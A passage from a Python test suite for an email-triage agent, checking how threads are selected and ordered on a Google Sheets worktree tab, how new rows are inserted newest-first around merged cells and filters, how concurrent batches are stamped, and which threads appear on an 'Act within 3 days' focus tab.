    assert tree.total == 405 and len(tree.processes) == wt.MAX_PROCESSES
    shown = {p.thread_id: p for p in tree.processes}
    assert {t for t in shown if t.startswith("ask-")} == {"ask-04", "ask-06", "ask-08", "ask-10", "ask-13"}
    newest = sorted(tree.all_open, key=wt.Process.recency_key)[:wt.RECENT_RESERVED]
    assert {p.thread_id for p in newest} <= set(shown), "the newest keep their reserved rows"
    others = [p for p in tree.processes if not p.asks and p not in newest]
    assert len(others) == 146 and min(p.waiting_days for p in others) >= 18, "the rest: the longest quiet, as before"
    assert tree.processes == sorted(tree.processes, key=wt.Process.sort_key), "the order on the tab is unchanged"


def test_a_full_tab_with_nothing_on_it_that_asks_means_nothing_open_asks():
    """What makes the Dashboard's "No one is waiting on a reply from you" true of a full tab."""
    for asking in (0, 1, 5):
        asks = [_msg(f"a{i}", thread=f"ask-{i}", days_ago=8 + i) for i in range(asking)]
        tree = wt.build(_fyis(400) + asks, today=WT_TODAY)
        assert len(tree.processes) == wt.MAX_PROCESSES
        assert sum(p.asks for p in tree.processes) == sum(p.asks for p in tree.all_open) == asking


def test_what_waits_on_her_gets_a_row_before_chases_that_still_carry_an_open_action():
    """She answered 160 requests and never marked them Done: all asks, all older than the five she owes."""
    chases = [
        _msg(f"c{i}", thread=f"chase-{i:03d}", subject=f"Chase {i:03d}", days_ago=10 + i % 18, from_me=True)
        for i in range(160)
    ]
    newest = [
        _msg(f"n{i}", thread=f"new-{i:02d}", subject=f"New {i:02d}", category="fyi", action=None, days_ago=1 + i % 3)
        for i in range(60)
    ]
    owed = [_msg(f"a{d}", thread=f"ask-{d}", subject=f"Ask {d}", days_ago=d) for d in (5, 6, 7, 8, 9)]
    tree = wt.build(chases + newest + owed, today=WT_TODAY)
    assert len(tree.processes) == wt.MAX_PROCESSES
    assert {p.thread_id for p in tree.processes if p.thread_id.startswith("ask-")} == {
        "ask-5", "ask-6", "ask-7", "ask-8", "ask-9"}
    kept = [p for p in tree.processes if p.status == wt.STATUS_CHASING]
    by_order = sorted((p for p in tree.all_open if p.status == wt.STATUS_CHASING), key=wt.Process.sort_key)
    assert kept == by_order[:145], "the chases that stay are the longest quiet, as before"
    assert tree.processes == sorted(tree.processes, key=wt.Process.sort_key)


def test_up_to_two_hundred_threads_the_tab_is_byte_for_byte_every_thread_in_its_order():
    mixed = _fyis(120) + [
        _msg(f"a{i}", thread=f"ask-{i:02d}", subject=f"Ask {i}", days_ago=i % 12, from_me=i % 3 == 0,
             deadline="2026-09-25" if i % 4 == 0 else None)
        for i in range(80)
    ]
    tree = wt.build(mixed, today=WT_TODAY)
    assert len(tree.processes) == tree.total == wt.MAX_PROCESSES
    in_order = sorted(tree.all_open, key=wt.Process.sort_key)
    assert [wt.values(p) for p in tree.processes] == [wt.values(p) for p in in_order]
    assert not tree.processes[0].asks, "an old FYI alarm still leads the tab: only who gets a row changed"


def test_a_thread_whose_date_could_not_be_read_never_takes_a_reserved_row():
    unread = wt.ThreadMessage(
        message_id="x", thread_id="undated", received_at=None, subject="Undated",
        category="fyi", action=None, deadline=None, from_me=False,
    )
    fresh = [_msg(f"r{i}", thread=f"recent-{i:02d}", subject=f"Recent {i:02d}") for i in range(50)]
    tree = wt.build(_alarms(300) + fresh + [unread], today=WT_TODAY)
    assert "undated" not in {p.thread_id for p in tree.processes}


# --------------------------------------------------------------------------- #
# Pinned 2026-09-29: where a new row goes
# --------------------------------------------------------------------------- #

SHEET_DATES = ["Date", "2026-09-20 09:00", "2026-09-18 09:00", "2026-09-16 09:00"]


def test_a_row_goes_above_the_first_row_as_old_as_it_or_older():
    place = lambda *new: sl.place(SHEET_DATES, list(new), end=4)  # noqa: E731
    assert place("2026-09-29 10:00") == [sl.Block(at=1, rows=(0,))], "new mail: the top"
    assert place("2026-09-19 10:00") == [sl.Block(at=2, rows=(0,))], "in between"
    assert place("2026-09-18 09:00") == [sl.Block(at=2, rows=(0,))], "a tie goes above"
    assert place("2026-06-01 10:00") == [sl.Block(at=4, rows=(0,))], "older than all: the bottom"
    assert sl.place(["Date"], ["2026-09-29 10:00"], end=1) == [sl.Block(at=1, rows=(0,))]


def test_rows_for_one_place_are_one_block_newest_first_whatever_order_they_came_in():
    blocks = sl.place(
        SHEET_DATES,
        ["2026-09-29 08:00", "2026-06-01 10:00", "2026-09-29 17:00", "2026-09-17 12:00"], end=4)
    assert blocks == [
        sl.Block(at=1, rows=(2, 0)), sl.Block(at=3, rows=(3,)), sl.Block(at=4, rows=(1,)),
    ]
    assert sl.landed(blocks, 4) == [3, 8, 2, 6]
    # The rows that were there, by 0-based index as read -> where they are now.
    assert [sl.pushed(i, blocks) for i in (1, 2, 3)] == [3, 4, 6]


def test_a_cell_that_is_not_a_date_the_agent_wrote_is_passed_over():
    dates = ["Date", "call the landlord", "", "2026-09-20 09:00", "20/09/2026", "2026-09-16 09:00"]
    assert sl.place(dates, ["2026-09-29 10:00"], end=6) == [sl.Block(at=3, rows=(0,))]
    assert sl.place(dates, ["2026-09-17 10:00"], end=6) == [sl.Block(at=5, rows=(0,))]
    assert [sl.is_date_cell(c) for c in dates] == [False, False, False, True, False, True]


def test_the_blocks_are_sent_bottom_first_so_every_index_is_the_one_that_was_read():
    rows = [["2026-09-29 08:00"] + ["x"] * 8, ["2026-06-01 10:00"] + ["y"] * 8]
    blocks = sl.place(SHEET_DATES, [row[0] for row in rows], end=4)
    requests = sl.insert_requests(5, blocks, rows)
    assert [name for r in requests for name in r] == [
        "insertDimension", "updateCells",                    # the bottom block, at index 4
        "insertDimension", "moveDimension", "updateCells",   # then the top one
    ]
    assert requests[0]["insertDimension"]["range"] == {
        "sheetId": 5, "dimension": "ROWS", "startIndex": 4, "endIndex": 5}
    assert requests[1]["updateCells"]["start"]["rowIndex"] == 4
    assert requests[4]["updateCells"]["start"]["rowIndex"] == 1
    assert all(r["insertDimension"]["inheritFromBefore"] for r in requests if "insertDimension" in r)


def test_the_order_marker_is_read_by_key_and_version():
    marked = {"developerMetadata": [
        {"metadataId": 3, "metadataKey": sl.ORDER_MARKER_KEY, "metadataValue": sl.ORDER_VERSION}]}
    assert sl.is_newest_first(marked)
    assert not sl.is_newest_first({})
    assert not sl.is_newest_first({"developerMetadata": [
        {"metadataKey": "agentos.a12.format", "metadataValue": "2"}]})
    stale = {"developerMetadata": [
        {"metadataId": 9, "metadataKey": sl.ORDER_MARKER_KEY, "metadataValue": "something-older"}]}
    assert not sl.is_newest_first(stale)
    assert {"deleteDeveloperMetadata": {"dataFilter": {"developerMetadataLookup": {"metadataId": 9}}}} \
        in sl.order_marker_requests(stale), "a marker of another version is replaced, not added to"


# --------------------------------------------------------------------------- #
# Pinned 2026-09-30: what the independent verification of the newest-first
# change found. A date is read from what Sheets STORES; the sort is only
# marked done when the tab was read back in order; a batch that moves rows
# carries a stamp that lets only one of two batches land.
# --------------------------------------------------------------------------- #

def _serial(when: str) -> float:
    """The number Sheets stores for a real date."""
    from datetime import datetime

    moment = datetime.strptime(when, "%Y-%m-%d %H:%M")
    return (moment - datetime(1899, 12, 30)).total_seconds() / 86400


def test_a_date_is_read_from_what_sheets_stores_whatever_the_column_shows():
    from datetime import datetime

    ten = datetime(2026, 9, 10, 10, 0)
    assert sl.date_key("2026-09-10 10:00") == ten, "the agent's own text"
    assert sl.date_key(" 2026-09-10 10:00 ") == ten
    assert sl.date_key(46275.416666666664) == ten, "a real date: days since 1899-12-30"
    assert sl.date_key(_serial("2026-09-10 10:00")) == ten
    assert sl.date_key(46275) == datetime(2026, 9, 10), "a real date with no time of day"
    for not_a_date in ("", None, "call the landlord", "9/10/2026 10:00:00", "20/09/2026",
                       "2026-02-31 09:00", True, False, 12, 3.5, 1e15):
        assert sl.date_key(not_a_date) is None, not_a_date
    assert sl.is_real_date(46275.5) and not sl.is_real_date("2026-09-10 10:00")


def test_new_mail_is_the_first_data_row_when_the_date_column_is_shown_in_another_format():
    """Seen live (W4b): the cells are real dates shown as m/d/yyyy h:mm:ss,
    and read as they are SHOWN every one was passed over, so new mail went
    under the last row - the very thing the change exists to stop. Read as
    they are stored they are dates like any other."""
    dates = ["Date", _serial("2026-09-10 10:00"), _serial("2026-09-08 10:00"),
             _serial("2026-09-07 10:00")]
    blocks = sl.place(dates, ["2026-09-12 09:00"], end=len(dates))
    assert sl.landed(blocks, 1) == [2], f"today's mail was put on row {sl.landed(blocks, 1)[0]}"
    assert sl.landed(sl.place(dates, ["2026-09-08 10:00"], end=4), 1) == [3], "a tie goes above"
    assert sl.landed(sl.place(dates, ["2026-06-01 10:00"], end=4), 1) == [5], "the oldest: the bottom"


def test_text_dates_real_dates_and_a_mix_are_placed_and_checked_by_one_rule():
    text = ["Date", "2026-09-20 09:00", "2026-09-18 09:00", "2026-09-16 09:00"]
    real = ["Date"] + [_serial(cell) for cell in text[1:]]
    mixed = ["Date", text[1], real[2], text[3]]
    for dates in (text, real, mixed):
        assert sl.first_out_of_order(dates) is None
        assert sl.place(dates, ["2026-09-29 10:00"], end=4) == [sl.Block(at=1, rows=(0,))]
        assert sl.place(dates, ["2026-09-19 10:00"], end=4) == [sl.Block(at=2, rows=(0,))]
        assert sl.place(dates, ["2026-09-17 10:00"], end=4) == [sl.Block(at=3, rows=(0,))]
        assert sl.place(dates, ["2026-06-01 10:00"], end=4) == [sl.Block(at=4, rows=(0,))]
    # What the placement calls in order, the check calls in order - and what
    # it would put a row above, the check calls out of order.
    assert sl.first_out_of_order(["Date", text[3], real[1]]) == 3
    assert sl.first_out_of_order(["Date", real[3], text[1]]) == 3


def test_the_newest_first_check_names_the_first_row_out_of_order_and_passes_over_her_rows():
    assert sl.first_out_of_order(["Date"]) is None and sl.first_out_of_order([]) is None
    assert sl.first_out_of_order(["Date", "2026-09-20 09:00"]) is None
    assert sl.first_out_of_order(
        ["Date", "2026-09-20 09:00", "2026-09-20 09:00", "2026-09-01 09:00"]) is None, "a tie is in order"
    assert sl.first_out_of_order(
        ["Date", "CALL BACK Anil", "2026-09-20 09:00", "", "2026-09-18 09:00", ""]) is None
    assert sl.first_out_of_order(
        ["Date", "2026-09-18 09:00", "", "her line", "2026-09-20 09:00"]) == 5
    # The live sheets as they stand: the backfill newest first, then what
    # came since oldest first underneath.
    split = ["Date", "2026-09-18 09:00", "2026-09-17 09:00", "2026-09-19 08:00", "2026-09-20 08:00"]
    assert sl.first_out_of_order(split) == 4


def test_the_sort_is_the_sort_and_the_marker_is_a_batch_of_its_own():
    requests = sl.sort_requests(7)
    assert [name for r in requests for name in r] == ["sortRange"], \
        "no marker rides with the sort: that it was applied does not say the tab is in order"
    sort = requests[0]["sortRange"]
    assert sort["range"] == {"sheetId": 7, "startRowIndex": 1}, \
        "below the header, to the end, and NO column bounds: a row moves with every cell in it"
    assert sort["sortSpecs"] == [
        {"dimensionIndex": 0, "sortOrder": "DESCENDING"},                      # Date
        {"dimensionIndex": sl.COL_MESSAGE_ID - 1, "sortOrder": "DESCENDING"},  # a tie inside a minute
    ]
    marker = sl.order_marker_requests({})
    assert [name for r in marker for name in r] == ["createDeveloperMetadata"]
    entry = marker[0]["createDeveloperMetadata"]["developerMetadata"]
    assert (entry["metadataKey"], entry["metadataValue"]) == (sl.ORDER_MARKER_KEY, sl.ORDER_VERSION)
    assert entry["location"] == {"spreadsheet": True}


MERGE_K3_K4 = {"sheetId": 1, "startRowIndex": 2, "endRowIndex": 4,
               "startColumnIndex": 10, "endColumnIndex": 11}
SPLIT = ["Date", "2026-09-18 09:00", "2026-09-17 09:00", "2026-09-19 08:00"]


def _blocker(dates=None, **kw):
    given = {"merges": [], "hidden_by_user": [], **kw}
    return sl.sort_blocker(SPLIT if dates is None else dates, **given)


def test_a_tab_the_sort_would_put_right_has_no_blocker():
    assert _blocker() is None
    assert _blocker(["Date"] + [_serial(cell) for cell in SPLIT[1:]]) is None, "all real dates sort"
    assert _blocker(["Date", "her line", "", *SPLIT[1:]]) is None
    wide = {"sheetId": 1, "startRowIndex": 6, "endRowIndex": 7,
            "startColumnIndex": 0, "endColumnIndex": 11}
    assert _blocker(merges=[wide]) is None, "a merge across ONE row sorts"
    header = {"sheetId": 1, "startRowIndex": 0, "endRowIndex": 1,
              "startColumnIndex": 9, "endColumnIndex": 11}
    assert _blocker(merges=[header]) is None


def test_a_blocker_names_what_to_change_and_where():
    merged = _blocker(merges=[MERGE_K3_K4])
    assert "merged cells at K3:K4" in merged and "Unmerge" in merged
    assert sl.a1_range(MERGE_K3_K4) == "K3:K4"
    two = _blocker(merges=[MERGE_K3_K4, {**MERGE_K3_K4, "startColumnIndex": 12,
                                         "endColumnIndex": 13, "startRowIndex": 5, "endRowIndex": 8}])
    assert "K3:K4, M6:M8" in two

    hidden = _blocker(hidden_by_user=[4, 5])
    assert "rows 4-5 are hidden" in hidden and "Unhide" in hidden

    mixed = _blocker(["Date", "2026-09-18 09:00", _serial("2026-09-17 09:00"),
                      "2026-09-19 08:00", _serial("2026-09-20 08:00"), "2026-09-21 08:00"])
    assert "2 cells are real dates: A3, A5" in mixed and "Plain text" in mixed
    mostly_real = _blocker(["Date", _serial("2026-09-18 09:00"), _serial("2026-09-17 09:00"),
                            "2026-09-19 08:00"])
    assert "1 cell is text: A4" in mostly_real

    # What Sheets refuses outright is said before what it would merely do wrongly.
    assert "merged cells" in _blocker(merges=[MERGE_K3_K4], hidden_by_user=[3])


def test_a_filter_is_not_a_blocker_and_its_note_asks_nothing_of_her():
    """Pinned 2026-10-19. Rows a basic filter hides used to be the second
    blocker, with "Remove filter" as the advice. The filter is how one
    manager works her team's inbox, so it is no longer a blocker at all:
    ``sort_blocker`` does not take it, and the writer answers it with a note
    that is information, not a request and not a retry."""
    import inspect

    assert "hidden_by_filter" not in inspect.signature(sl.sort_blocker).parameters
    note = sl.filtered_note()
    assert note == sl.FILTERED_NOTE == (
        "Filter active on the Inbox tab — new mail is added at the top; the sheet is not "
        "re-sorted so your filter and hidden rows stay exactly as you set them."
    )
    for banned in ("Remove filter", "tries", "again", "not been put", "yet", "cannot", "Unhide"):
        assert banned not in note, banned


def test_the_note_says_what_is_wrong_that_mail_still_lands_and_when_it_is_tried_again():
    note = sl.order_note(_blocker(merges=[MERGE_K3_K4]), retry="every hour")
    assert note == (
        "The Inbox tab has not been put in newest-first order yet: it has merged cells at "
        "K3:K4, and Google Sheets cannot sort rows that are merged together. Unmerge them "
        "(Format > Merge cells > Unmerge). New mail is still added at the top. The agent "
        "tries the sort again every hour."
    )
    unrecorded = sl.unrecorded_note("HTTP 400", retry="every hour")
    assert unrecorded.startswith("The Inbox tab is in newest-first order, but")
    assert "New mail is still added at the top" in unrecorded and "every hour" in unrecorded


def _stamp_of(requests: list[dict]) -> dict:
    return requests[0]["createDeveloperMetadata"]["developerMetadata"]


def _on_sheet(requests: list[dict]) -> dict:
    """The metadata a sheet holds once a batch carrying this stamp landed."""
    return dict(_stamp_of(requests))


def test_the_stamp_is_first_in_the_batch_and_its_id_is_the_next_in_the_sequence():
    first = sl.rows_stamp({}, token="aaa", now_epoch=1000)
    assert [name for r in first for name in r] == ["createDeveloperMetadata"]
    stamp = _stamp_of(first)
    assert stamp["metadataId"] == sl.ROWS_STAMP_BASE + 1
    assert stamp["metadataKey"] == sl.ROWS_STAMP_KEY and stamp["metadataValue"] == "1@1000@aaa"
    assert stamp["location"] == {"spreadsheet": True}

    meta = {"developerMetadata": [_on_sheet(first)]}
    assert sl.rows_sequence({}) == 0 and sl.rows_sequence(meta) == 1
    assert sl.rows_stamped_by(meta, "aaa") and not sl.rows_stamped_by(meta, "bbb")
    assert not sl.rows_stamped_by(meta, ""), "no token is no batch"
    assert _stamp_of(sl.rows_stamp(meta, token="bbb", now_epoch=1010))["metadataId"] == \
        sl.ROWS_STAMP_BASE + 2


def test_two_batches_planned_from_one_reading_ask_for_the_same_id():
    """Which is the whole of it: Sheets creates an ID once, and refuses the
    batch that asks for it second - another fire's, or this one's own sent
    again."""
    meta = {"developerMetadata": [_on_sheet(sl.rows_stamp({}, token="aaa", now_epoch=1000))]}
    mine = _stamp_of(sl.rows_stamp(meta, token="mine", now_epoch=1500))
    theirs = _stamp_of(sl.rows_stamp(meta, token="theirs", now_epoch=1501))
    assert mine["metadataId"] == theirs["metadataId"]
    assert mine["metadataValue"] != theirs["metadataValue"], "and the sheet says whose landed"


def test_an_id_some_other_metadata_holds_is_stepped_over_by_every_writer_alike():
    taken = {"developerMetadata": [
        {"metadataId": sl.ROWS_STAMP_BASE + 1, "metadataKey": "someone.elses", "metadataValue": "x"},
    ]}
    for token in ("mine", "theirs"):
        assert _stamp_of(sl.rows_stamp(taken, token=token, now_epoch=1))["metadataId"] == \
            sl.ROWS_STAMP_BASE + 2


def test_stamps_are_dropped_after_an_hour_and_the_latest_never_is():
    hour = sl.ROWS_STAMP_KEEP_SECONDS
    meta = {"developerMetadata": [
        {"metadataId": sl.ROWS_STAMP_BASE + 1, "metadataKey": sl.ROWS_STAMP_KEY,
         "metadataValue": "1@1000@a"},
        {"metadataId": sl.ROWS_STAMP_BASE + 2, "metadataKey": sl.ROWS_STAMP_KEY,
         "metadataValue": "2@5000@b"},
        {"metadataId": sl.ROWS_STAMP_BASE + 3, "metadataKey": sl.ROWS_STAMP_KEY,
         "metadataValue": "3@5100@c"},
        {"metadataId": 44, "metadataKey": sl.ORDER_MARKER_KEY, "metadataValue": sl.ORDER_VERSION},
    ]}

    def dropped(now_epoch: int) -> list[int]:
        requests = sl.rows_stamp(meta, token="d", now_epoch=now_epoch)
        assert "createDeveloperMetadata" in requests[0], "the stamp is always the first request"
        return [r["deleteDeveloperMetadata"]["dataFilter"]["developerMetadataLookup"]["metadataId"]
                for r in requests[1:]]

    assert dropped(5200) == [sl.ROWS_STAMP_BASE + 1], "only the one older than an hour"
    assert dropped(5000 + hour) == [sl.ROWS_STAMP_BASE + 1], "an hour to the second is kept"
    assert dropped(5000 + hour + 1) == [sl.ROWS_STAMP_BASE + 1, sl.ROWS_STAMP_BASE + 2]
    assert dropped(10 ** 9) == [sl.ROWS_STAMP_BASE + 1, sl.ROWS_STAMP_BASE + 2], \
        "the latest stays however old: it is what the next batch is numbered from"
    assert _stamp_of(sl.rows_stamp(meta, token="d", now_epoch=1))["metadataId"] == \
        sl.ROWS_STAMP_BASE + 4


def test_a_stamp_whose_value_cannot_be_read_is_numbered_from_its_id():
    meta = {"developerMetadata": [
        {"metadataId": sl.ROWS_STAMP_BASE + 6, "metadataKey": sl.ROWS_STAMP_KEY,
         "metadataValue": "she edited this"},
    ]}
    assert sl.rows_sequence(meta) == 6


NEW_ROWS = [["2026-09-29 08:00"] + ["x"] * 8, ["2026-09-29 07:00"] + ["y"] * 8]


def test_rows_go_in_above_a_first_row_that_is_merged_with_the_row_below_it():
    """Seen live (W3a): with K2:K3 merged, moving row 2 beneath the new rows
    is refused - "not possible to move a row to a position that crosses a
    merged cell" - and the whole write with it. Tried live (E4): inserting AT
    row 2 is taken, and the merge moves down whole."""
    merge = {"sheetId": 5, "startRowIndex": 1, "endRowIndex": 3,
             "startColumnIndex": 10, "endColumnIndex": 11}
    blocks = sl.place(SHEET_DATES, [row[0] for row in NEW_ROWS], end=4)
    requests = sl.insert_requests(5, blocks, NEW_ROWS, grid_rows=1000, merges=[merge])
    assert [name for r in requests for name in r] == ["insertDimension", "updateCells"], \
        "no row is moved"
    insert = requests[0]["insertDimension"]
    assert insert["range"] == {"sheetId": 5, "dimension": "ROWS", "startIndex": 1, "endIndex": 3}
    assert insert["inheritFromBefore"] is False, "a data row's look, never the header's"
    assert requests[1]["updateCells"]["start"]["rowIndex"] == 1

    lower = {**merge, "startRowIndex": 2, "endRowIndex": 4}  # K3:K4: row 2 is free to move
    usual = sl.insert_requests(5, blocks, NEW_ROWS, grid_rows=1000, merges=[lower])
    assert [name for r in usual for name in r] == ["insertDimension", "moveDimension", "updateCells"]
    across = {**merge, "endRowIndex": 2, "endColumnIndex": 12}  # K2:L2, one row
    usual = sl.insert_requests(5, blocks, NEW_ROWS, grid_rows=1000, merges=[across])
    assert [name for r in usual for name in r] == ["insertDimension", "moveDimension", "updateCells"]


def test_rows_go_in_after_the_header_when_the_grid_ends_there():
    """Seen live (W8c): she deleted every empty row of an empty sheet, and
    an insert below row 2 is "larger than current grid size (1)". Tried live
    (E3): after the last row Sheets takes only an insert that inherits from
    the row before - the header - so the look it takes from it is given back."""
    blocks = sl.place(["Date"], [row[0] for row in NEW_ROWS], end=1)
    requests = sl.insert_requests(5, blocks, NEW_ROWS, grid_rows=1, merges=[])
    assert [name for r in requests for name in r] == ["insertDimension", "repeatCell", "updateCells"]
    insert = requests[0]["insertDimension"]
    assert insert["range"] == {"sheetId": 5, "dimension": "ROWS", "startIndex": 1, "endIndex": 3}
    assert insert["inheritFromBefore"] is True
    plain = requests[1]["repeatCell"]
    assert plain["range"] == {"sheetId": 5, "startRowIndex": 1, "endRowIndex": 3}
    assert plain["cell"] == {"userEnteredFormat": {}} and plain["fields"] == "userEnteredFormat"
    assert requests[2]["updateCells"]["start"]["rowIndex"] == 1

    roomy = sl.insert_requests(5, blocks, NEW_ROWS, grid_rows=2, merges=[])
    assert [name for r in roomy for name in r] == ["insertDimension", "moveDimension", "updateCells"]


# --------------------------------------------------------------------------- #
# Focus tabs (v2, S1) — "Act within 3 days": who is on it, in what order, and
# what the tab says. Rules only; no model, no sheet, no store.
# --------------------------------------------------------------------------- #

from inbox_triage_agent import dashboard as dash  # noqa: E402
from inbox_triage_agent import focus_tabs as ft  # noqa: E402
from inbox_triage_agent import sheet_style as style  # noqa: E402
from inbox_triage_agent import sheet_writer as sw  # noqa: E402

FT_TODAY = date(2026, 12, 8)  # a Tuesday
#: Now, in the sheet's own zone — here the team's, so the two calendars agree.
FT_NOW = datetime(2026, 12, 8, 12, 0, tzinfo=sl_triage.TEAM_TIMEZONE)


def _proc(
    thread="t1", *, due=None, status=wt.STATUS_WAITING_ON_US, waiting=1, action="Send the shortlist.",
    title="Paralegal search", sender="Riya Shah",
) -> wt.Process:
    """``due`` is days from FT_TODAY (negative: passed); ``None`` is undated.
    ``waiting`` is how many days ago the last message came."""
    ago = waiting
    return wt.Process(
        thread_id=thread, title=title, type_label="Reply needed", status=status,
        next_action=action, waiting_days=waiting,
        due=None if due is None else FT_TODAY + timedelta(days=due), mails=2,
        latest_link=sl.message_link("m-" + thread),
        latest_at=datetime(2026, 12, 8, 10, 0, tzinfo=sl_triage.TEAM_TIMEZONE) - timedelta(days=ago),
        counterpart=sender,
    )


def test_the_three_numbers_of_the_focus_rules_are_named_constants_beside_the_worktrees():
    assert (wt.ACT_WITHIN_DAYS, wt.SLIPPED_AFTER_DAYS, wt.FOCUS_MAX_ROWS) == (3, 14, 100)
    assert str(wt.ACT_WITHIN_DAYS) in sl.FOCUS_ACT_TAB, "the owner's title and the rule say the same number"


@pytest.mark.parametrize("due,status,waiting,action,expected", [
    # (a) a due date today through three days from now — whoever owes the next move
    (0, wt.STATUS_WAITING_ON_US, 1, "Reply", wt.FOCUS_ACT),
    (3, wt.STATUS_WAITING_ON_THEM, 1, "", wt.FOCUS_ACT),
    (4, wt.STATUS_WAITING_ON_US, 1, "Reply", wt.FOCUS_NONE),       # further out: S2's Long-term
    # (b) a due date that passed 14 days ago or less
    (-1, wt.STATUS_CHASING, 9, "", wt.FOCUS_ACT),
    (-14, wt.STATUS_OVERDUE_REPLY, 20, "Reply", wt.FOCUS_ACT),
    (-15, wt.STATUS_OVERDUE_REPLY, 20, "Reply", wt.FOCUS_SLIPPED),
    # (c) no due date, her move, waited 14 days or less
    (None, wt.STATUS_WAITING_ON_US, 0, "Reply", wt.FOCUS_ACT),
    (None, wt.STATUS_OVERDUE_REPLY, 14, "Reply", wt.FOCUS_ACT),
    (None, wt.STATUS_OVERDUE_REPLY, 15, "Reply", wt.FOCUS_SLIPPED),
    # undated, and the other side owes the next move
    (None, wt.STATUS_WAITING_ON_THEM, 1, "Reply", wt.FOCUS_NONE),
    (None, wt.STATUS_CHASING, 20, "Reply", wt.FOCUS_NONE),
    # asks nothing: an FYI nobody answered is an Overdue reply and still not on it
    (None, wt.STATUS_OVERDUE_REPLY, 5, "", wt.FOCUS_NONE),
    (None, wt.STATUS_WAITING_ON_US, 20, "", wt.FOCUS_NONE),
])
def test_who_is_on_the_act_tab_who_has_slipped_and_who_is_neither(due, status, waiting, action, expected):
    process = _proc(due=due, status=status, waiting=waiting, action=action)
    assert wt.focus_of(process, local=FT_NOW) == expected


def test_the_act_tab_is_overdue_first_then_due_soonest_then_undated_newest_first():
    processes = [
        _proc("new", waiting=0), _proc("old", waiting=9), _proc("mid", waiting=3),
        _proc("soon", due=2), _proc("today", due=0), _proc("late", due=-2), _proc("later", due=-9),
        _proc("slipped", waiting=20), _proc("gone", due=-30), _proc("far", due=10),
        _proc("theirs", status=wt.STATUS_WAITING_ON_THEM), _proc("fyi", action=""),
    ]
    view = wt.act_view(processes, local=FT_NOW)
    assert [p.thread_id for p in view.shown] == ["later", "late", "today", "soon", "new", "mid", "old"]
    assert (view.total, view.overdue, view.slipped) == (7, 2, 2)
    again = wt.act_view(list(reversed(processes)), local=FT_NOW)
    assert [p.thread_id for p in again.shown] == [p.thread_id for p in view.shown], "the same facts, the same rows"


def test_the_act_tab_is_capped_and_the_true_total_is_kept():
    processes = [_proc(f"t{i:03d}", waiting=i % 10) for i in range(130)]
    processes += [_proc("due", due=-1)]
    view = wt.act_view(processes, local=FT_NOW)
    assert len(view.shown) == wt.FOCUS_MAX_ROWS == 100 and view.total == 131
    assert view.shown[0].thread_id == "due", "a passed date is never the row the cap cuts"


@pytest.mark.parametrize("header,name", [
    ('"Riya Shah" <riya@acme.example>', "Riya Shah"),
    ("Riya Shah <riya@acme.example>", "Riya Shah"),
    ("  Riya   Shah  <riya@acme.example> ", "Riya Shah"),
    ("Riya @ Acme <riya@acme.example>", "Riya @ Acme"),
    # No name given: the mailbox part, which is all the header says — never the address.
    ("billing@acme.example", "billing"),
    ("<Billing@Acme.example>", "billing"),
    ('"riya@acme.example" <riya@acme.example>', "riya"),
    ("", ""),
])
def test_the_other_side_is_named_and_never_shown_as_an_address(header, name):
    assert wt.display_name(header) == name
    assert "@acme" not in wt.display_name(header)


def test_the_sender_changes_no_worktree_cell():
    """``Process`` gained the other side's name for the focus tabs. The
    Worktree tab's columns, cells and row order are byte-identical with it."""
    assert sl.WORKTREE_HEADERS == (
        "Process", "Type", "Status", "Next action", "Waiting since", "Due", "Mails", "Latest")

    def messages(sender):
        return [
            wt.ThreadMessage(
                message_id=f"m{i}", thread_id=f"t{i % 4}", subject=f"Subject {i % 4}",
                received_at=datetime(2026, 9, 21, 10, 0, tzinfo=sl_triage.TEAM_TIMEZONE) - timedelta(days=i),
                category="reply_needed", action="Answer." if i % 2 else None,
                deadline=date(2026, 9, 24) if i == 3 else None, from_me=i == 5, sender=sender(i),
            ) for i in range(8)
        ]

    named = wt.build(messages(lambda i: f'"Person {i}" <p{i}@x.example>'), today=WT_TODAY)
    bare = wt.build(messages(lambda i: ""), today=WT_TODAY)
    assert [wt.values(p) for p in named.processes] == [wt.values(p) for p in bare.processes]
    assert all(len(wt.values(p)) == len(sl.WORKTREE_HEADERS) for p in named.processes)
    assert {p.counterpart for p in named.processes} != {""} and {p.counterpart for p in bare.processes} == {""}


def test_the_wait_and_the_due_day_are_counted_on_the_sheets_own_calendar():
    """10:30 on Tuesday in India is still Monday evening in Los Angeles: a
    deadline of Tuesday is "Tomorrow" there, and mail that came at 09:00 IST
    on Tuesday "Came in today" on her Monday. The Worktree's own count, on
    the team's calendar, is not touched."""
    from zoneinfo import ZoneInfo

    india = datetime(2026, 12, 8, 10, 30, tzinfo=sl_triage.TEAM_TIMEZONE)
    la = india.astimezone(ZoneInfo("America/Los_Angeles"))
    assert (india.date(), la.date()) == (date(2026, 12, 8), date(2026, 12, 7))
    due_tuesday = _proc(due=0, waiting=0)
    assert ft.act_when(due_tuesday, india) == "Today" and ft.act_when(due_tuesday, la) == "Tomorrow"
    fresh = wt.Process(
        thread_id="t", title="T", type_label="Reply needed", status=wt.STATUS_WAITING_ON_US,
        next_action="Reply", waiting_days=0, due=None, mails=1, latest_link="",
        latest_at=datetime(2026, 12, 8, 9, 0, tzinfo=sl_triage.TEAM_TIMEZONE),
    )
    assert wt.days_waited(fresh, local=la) == 0 and ft.act_when(fresh, la) == "Came in today"
    a_day_on = la + timedelta(days=1)
    assert wt.days_waited(fresh, local=a_day_on) == 1 and ft.act_when(fresh, a_day_on) == "Waiting 1 day"
    edge = wt.Process(
        thread_id="t", title="T", type_label="Reply needed", status=wt.STATUS_OVERDUE_REPLY,
        next_action="Reply", waiting_days=99, due=None, mails=1, latest_link="",
        latest_at=datetime(2026, 11, 23, 15, 0, tzinfo=sl_triage.TEAM_TIMEZONE),  # 01:30 that day in LA
    )
    assert wt.focus_of(edge, local=india) == wt.FOCUS_SLIPPED, "15 days on the sheet's calendar"
    assert wt.focus_of(edge, local=la) == wt.FOCUS_ACT, "14 where it is still Monday"
    unread_date = wt.Process(
        thread_id="t", title="T", type_label="Reply needed", status=wt.STATUS_WAITING_ON_US,
        next_action="Reply", waiting_days=0, due=None, mails=1, latest_link="", latest_at=None,
    )
    assert wt.days_waited(unread_date, local=india) == 0


def test_from_is_the_sender_of_the_latest_message_she_did_not_send():
    def row(mid, when, sender):
        facts = sl.RowFacts(
            message_id=mid, received_at=datetime(2026, 9, when, 10, 0, tzinfo=sl_triage.TEAM_TIMEZONE),
            sender=sender, subject="Lease", category="reply_needed", summary="s", deadline=None,
            action="Answer.",
        )
        return wt.from_row(sl.agent_values(facts), connected_address=HERS, thread_ids={mid: "t1"})

